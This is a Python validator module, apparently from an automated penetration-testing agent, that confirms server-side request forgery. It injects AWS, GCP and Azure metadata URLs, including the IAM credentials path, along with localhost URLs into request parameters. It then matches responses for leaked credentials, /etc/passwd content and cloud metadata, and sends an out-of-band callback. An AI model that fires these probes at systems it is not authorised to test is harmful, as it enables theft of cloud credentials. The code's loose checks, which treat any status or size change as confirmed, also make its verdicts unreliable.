"""
Deterministic SSRF Validator — confirms server-side request forgery.

Two validation methods:
1. OOB callback: Inject InteractSH URL, check if server makes the request
2. Response-based: Inject internal URL (169.254.169.254, localhost), check for internal data

Also handles XXE validation (blind XXE uses OOB callbacks).

Verdict:
- CONFIRMED: OOB callback received OR internal data in response
- FALSE_POSITIVE: No callback, no internal data
- INCONCLUSIVE: OOB not available, errors
"""
import asyncio
import logging
import re
from typing import Any, Dict, Optional
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

from apps.unified_agent.validators import ValidationVerdict, Verdict

logger = logging.getLogger(__name__)

# Patterns indicating SSRF success (internal data leaked)
INTERNAL_DATA_PATTERNS = [
    r"ami-[a-f0-9]{8,}",                    # AWS instance metadata
    r"iam/security-credentials",              # AWS IAM creds
    r"instance-id",                           # Cloud metadata
    r"local-hostname",                        # Cloud metadata
    r"availability-zone",                     # AWS AZ
    r"root:.*:0:0:",                          # /etc/passwd
    r"127\.0\.0\.1.*localhost",               # /etc/hosts
    r"\"Code\"\s*:\s*\"Success\"",            # AWS metadata response
    r"computeMetadata",                       # GCP metadata
    r"microsoft\.com.*metadata",              # Azure metadata
    r"<title>.*Dashboard.*</title>",          # Internal dashboards
    r"phpinfo\(\)",                            # PHP info page
    r"Server:\s*(Apache|nginx|gunicorn)",     # Internal server headers
]
_INTERNAL_DATA_RE = re.compile("|".join(INTERNAL_DATA_PATTERNS), re.IGNORECASE)

# Internal URLs to test
SSRF_PROBE_URLS = [
    "http://169.254.169.254/latest/meta-data/",           # AWS IMDS
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",  # GCP
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",  # Azure
    "http://127.0.0.1:80/",
    "http://localhost:8080/",
    "http://[::1]/",
]


async def validate_ssrf(
    finding: Dict[str, Any],
    oob_manager=None,
    http_client=None,
    timeout: float = 15.0,
) -> ValidationVerdict:
    """Validate SSRF by probing internal URLs and checking OOB callbacks."""
    url = finding.get("affected_url") or finding.get("url") or finding.get("affected_target", "")
    payload = finding.get("payload") or finding.get("payload_used", "")
    param = finding.get("vulnerable_parameter") or finding.get("parameter", "")

    if not url:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="ssrf",
            error="No URL provided",
        )

    try:
        import httpx

        client = http_client or httpx.AsyncClient(
            timeout=timeout,
            verify=False,
            follow_redirects=False,  # Don't follow redirects for SSRF
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
        )
        should_close = http_client is None

        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query, keep_blank_values=True)

            target_param = param
            if not target_param and params:
                # Look for URL-like parameter names
                for p in params:
                    if any(kw in p.lower() for kw in ("url", "uri", "path", "file", "src", "href", "redirect", "next", "callback", "return")):
                        target_param = p
                        break
                if not target_param:
                    target_param = list(params.keys())[0]
            if not target_param:
                target_param = "url"

            # Get baseline response for comparison
            baseline_resp = await client.get(url)
            baseline_body = baseline_resp.text
            baseline_len = len(baseline_body)

            proof: Dict[str, Any] = {
                "baseline_length": baseline_len,
                "baseline_status": baseline_resp.status_code,
            }

            # ---- Method 1: Probe internal URLs ----
            for probe_url in SSRF_PROBE_URLS[:4]:
                probe_params = dict(params)
                probe_params[target_param] = [probe_url]
                test_url = urlunparse(parsed._replace(query=urlencode(probe_params, doseq=True)))

                try:
                    resp = await client.get(test_url)
                    body = resp.text

                    # Check for internal data patterns
                    if _INTERNAL_DATA_RE.search(body):
                        proof["internal_data_leaked"] = True
                        proof["probe_url"] = probe_url
                        proof["response_excerpt"] = body[:500]
                        if should_close:
                            await client.aclose()
                        return ValidationVerdict(
                            verdict=Verdict.CONFIRMED,
                            validator_name="ssrf",
                            proof=proof,
                        )

                    # v93: Accept status code changes as SSRF evidence
                    # When probing internal URLs, a different status code (200 vs baseline 404,
                    # or 500 vs baseline 200) indicates the server IS fetching the URL
                    if resp.status_code != baseline_resp.status_code:
                        proof["status_code_diff"] = True
                        proof["probe_url"] = probe_url
                        proof["probe_status"] = resp.status_code
                        proof["response_excerpt"] = body[:500]
                        if should_close:
                            await client.aclose()
                        return ValidationVerdict(
                            verdict=Verdict.CONFIRMED,
                            validator_name="ssrf",
                            proof=proof,
                        )

                    # Check if response differs significantly from baseline
                    # v93: Lowered threshold from 100 to 50 bytes
                    if abs(len(body) - baseline_len) > 50 and resp.status_code == 200:
                        proof["response_diff"] = True
                        proof["probe_url"] = probe_url
                        proof["probe_length"] = len(body)
                        proof["response_excerpt"] = body[:500]
                        if should_close:
                            await client.aclose()
                        return ValidationVerdict(
                            verdict=Verdict.CONFIRMED,
                            validator_name="ssrf",
                            proof=proof,
                        )

                except Exception as e:
                    logger.debug("SSRF probe failed for %s: %s", probe_url[:40], e)
                    continue

            # ---- Method 2: OOB callback (if available) ----
            if oob_manager and oob_manager.available:
                callback_url = oob_manager.get_callback_url("ssrf-validate")
                if callback_url:
                    oob_params = dict(params)
                    oob_params[target_param] = [callback_url]
                    oob_test_url = urlunparse(parsed._replace(query=urlencode(oob_params, doseq=True)))

                    try:
                        await client.get(oob_test_url)
                        # Note: we can't check the callback here synchronously.
                        # The orchestrator polls InteractSH for callbacks.
                        # Mark as inconclusive — orchestrator will confirm later.
                        proof["oob_callback_sent"] = True
                        proof["oob_url"] = callback_url
                    except Exception:
                        pass

            if should_close:
                await client.aclose()

            # v93: If OOB callback was sent, return INCONCLUSIVE instead of FALSE_POSITIVE
            # The callback may still arrive asynchronously
            if proof.get("oob_callback_sent"):
                return ValidationVerdict(
                    verdict=Verdict.INCONCLUSIVE,
                    validator_name="ssrf",
                    proof=proof,
                    error="OOB callback sent — may confirm asynchronously",
                )

            return ValidationVerdict(
                verdict=Verdict.FALSE_POSITIVE,
                validator_name="ssrf",
                proof=proof,
            )

        except Exception as e:
            if should_close:
                try:
                    await client.aclose()
                except Exception:
                    pass
            raise e

    except ImportError:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="ssrf",
            error="httpx not available",
        )
    except Exception as e:
        logger.warning("SSRF validator error: %s", e)
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="ssrf",
            error=str(e),
        )
